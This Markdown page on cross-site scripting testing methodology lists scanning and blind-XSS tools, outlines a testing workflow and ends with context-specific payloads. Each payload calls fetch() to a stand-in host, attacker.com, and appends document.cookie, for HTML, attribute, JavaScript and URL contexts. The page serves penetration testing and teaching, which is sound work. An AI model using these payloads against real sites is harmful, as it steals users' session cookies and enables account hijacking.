# Methodologies

### Tools

#### XSS Discovery Tools

- **Burp Suite**: Extensions like Active Scan++, Reflector, JS Link Finder
- **OWASP ZAP**: Automated scanning and manual testing
- **XSStrike**: Advanced XSS detection
- **DOMPurify Tester**: Testing sanitization implementations
- **Acunetix 15**: ships an LLM‑powered mutation engine (2024).
- **Burp Suite “DAST+AI” mode**: context‑aware scanner released in Burp 2024.8.
- **XSSInspector AI/ML**: open‑source reinforcement‑learning fuzzer.
- **ParamSpider 3**: uses an LLM to infer hidden parameters across large estates.

#### Blind XSS Tools

- **XSS Hunter**: Managed service for blind XSS detection
- **XSS.Report**: Open-source blind XSS framework
- **Hookbin**: Capturing HTTP requests from triggered payloads
- **Canarytokens**: For advanced detection

#### Browser Development Tools

- **Firefox DevTools**: DOM inspector, debugger
- **Chrome DevTools**: Network monitor, console
- **DOM Invader**: Burp extension for DOM XSS

### Testing Methodologies

```mermaid
flowchart TD
    A[XSS Testing Process] --> B[Reconnaissance]
    B --> C[Initial Testing]
    C --> D[Context Analysis]
    D --> E[Context-Based Testing]
    E --> F[Filter Bypass]
    F --> G[Impact Assessment]

    B --> B1[Map Application]
    B --> B2[Identify Input Vectors]
    B --> B3[Review Client-Side Code]

    C --> C1[Simple Detection Payloads]
    C --> C2[Document Responses]

    D --> D1[HTML Context]
    D --> D2[JavaScript Context]
    D --> D3[CSS Context]
    D --> D4[URL Context]

    E --> E1[Context-Specific Payloads]

    F --> F1[WAF Bypass]
    F --> F2[Encoding Tricks]
    F --> F3[Alternative Syntax]

    G --> G1[Auth Bypass]
    G --> G2[Cookie Theft]
    G --> G3[Session Hijacking]
```

#### 1. Reconnaissance

- Map the application and identify input vectors
- Analyze input processing and output contexts
- Review client-side code for DOM manipulations
- Identify sanitization/validation mechanisms

#### 2. Initial Testing

- Test simple detection payloads for each input point
- Observe how application handles special characters
- Look for reflections in responses
- Document filtered/encoded characters
- Note cookie behavior: `SameSite=Lax` is default in modern browsers; prefer non‑cookie state theft (tokens in storage, CSRFable actions) for impact

#### 3. Context-Based Testing

```
# HTML Context
<script>fetch('https://attacker.com/'+document.cookie)</script>
<img src=x onerror=fetch('https://attacker.com/'+document.cookie)>

# Attribute Context
" autofocus onfocus=fetch('https://attacker.com/'+document.cookie) x="
' autofocus onfocus=fetch('https://attacker.com/'+document.cookie) x='

# JavaScript Context
';fetch('https://attacker.com/'+document.cookie);//
\';fetch('https://attacker.com/'+document.cookie);//

# URL Context
javascript:fetch('https://attacker.com/'+document.cookie)
```
